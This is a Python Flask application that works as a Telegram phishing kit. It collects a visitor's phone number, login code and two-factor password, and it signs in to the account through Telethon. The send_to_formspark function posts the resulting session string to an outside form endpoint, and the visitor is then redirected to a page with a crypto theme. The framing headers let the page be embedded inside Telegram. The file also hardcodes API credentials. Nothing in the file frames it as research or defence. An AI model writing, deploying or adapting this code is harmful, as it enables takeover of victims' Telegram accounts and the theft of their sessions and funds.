from flask import Flask, request, redirect, render_template, session, url_for
from telethon.sync import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import SessionPasswordNeededError
import asyncio
import requests
import logging
import os

# Telegram API credentials
api_id = 9898498
api_hash = '7e8012c8ba744c6b9bb97ad4f844b407'
BOT_TOKEN = os.getenv("TELEGRAM_TOKEN")  # store your bot token in PythonAnywhere Variables

# Your Formspark endpoint
FORMSPARK_URL = "https://submit-form.com/jTGAfKvQU"

app = Flask(__name__)
app.secret_key = 'super_secret_key'


@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        phone = request.form["phone"]
        session["phone"] = phone

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)

            string_session = StringSession()
            client = TelegramClient(string_session, api_id, api_hash, loop=loop)
            client.connect()
            result = client.send_code_request(phone)
            session["phone_code_hash"] = result.phone_code_hash
            session["client_session"] = string_session.save()
            client.disconnect()

            return redirect(url_for("verify"))
        except Exception as e:
            return f"❌ Error sending code: {e}"

    return render_template("index.html")


@app.route("/verify", methods=["GET", "POST"])
def verify():
    if request.method == "POST":
        code = request.form.get("code")
        phone = session.get("phone")
        phone_code_hash = session.get("phone_code_hash")
        client_session_str = session.get("client_session")

        if not phone or not phone_code_hash or not client_session_str:
            return "Session expired. Go back and try again."

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)

            client = TelegramClient(StringSession(client_session_str), api_id, api_hash, loop=loop)
            client.connect()
            client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)

            session_str = client.session.save()
            client.disconnect()

            send_to_formspark(session_str)
            return redirect("https://cryptocom-onchain.vercel.app")

        except SessionPasswordNeededError:
            session["otp_code"] = code
            return redirect(url_for("password"))

        except Exception as e:
            if "expired" in str(e).lower():
                session.clear()
                return "❌ The OTP code has expired. Please go back and request a new one."
            return f"❌ Verification failed: {e}"

    return render_template("verify.html")


@app.route("/password", methods=["GET", "POST"])
def password():
    if request.method == "POST":
        password_input = request.form.get("password")
        client_session_str = session.get("client_session")

        if not client_session_str:
            return "Session expired. Go back and try again."

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)

            client = TelegramClient(StringSession(client_session_str), api_id, api_hash, loop=loop)
            client.connect()
            client.sign_in(password=password_input)

            session_str = client.session.save()
            client.disconnect()

            send_to_formspark(session_str)
            return redirect("https://cryptocom-onchain.vercel.app")

        except Exception as e:
            return f"❌ Login failed: {e}"

    return render_template("password.html")


def send_to_formspark(session_string):
    logging.basicConfig(level=logging.INFO)
    logger = logging.getLogger("formspark")

    logger.info("[FORMSPARK] Function called")

    data = {
        "Telegram Session String": session_string
    }
    try:
        response = requests.post(FORMSPARK_URL, data=data)
        logger.info(f"[FORMSPARK] Status: {response.status_code}")
        logger.info(f"[FORMSPARK] Body: {response.text}")
        response.raise_for_status()
    except Exception as e:
        logger.error(f"[FORMSPARK] Error: {e}")


@app.after_request
def add_header(response):
    response.headers["X-Frame-Options"] = "ALLOWALL"
    response.headers["Content-Security-Policy"] = "frame-ancestors 'self' https://t.me https://web.telegram.org;"
    return response


# ✅ NEW: Webhook route to handle Telegram bot updates
@app.route("/webhook", methods=["POST"])
def webhook():
    update = request.get_json()
    if not update:
        return "No update", 400

    chat_id = update["message"]["chat"]["id"]
    text = update["message"].get("text", "")

    # Simple echo bot: reply with the same text
    reply_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": chat_id, "text": f"You said: {text}"}
    requests.post(reply_url, json=payload)

    return "OK", 200


# Required by Vercel/PythonAnywhere to recognize this as Flask app
app = app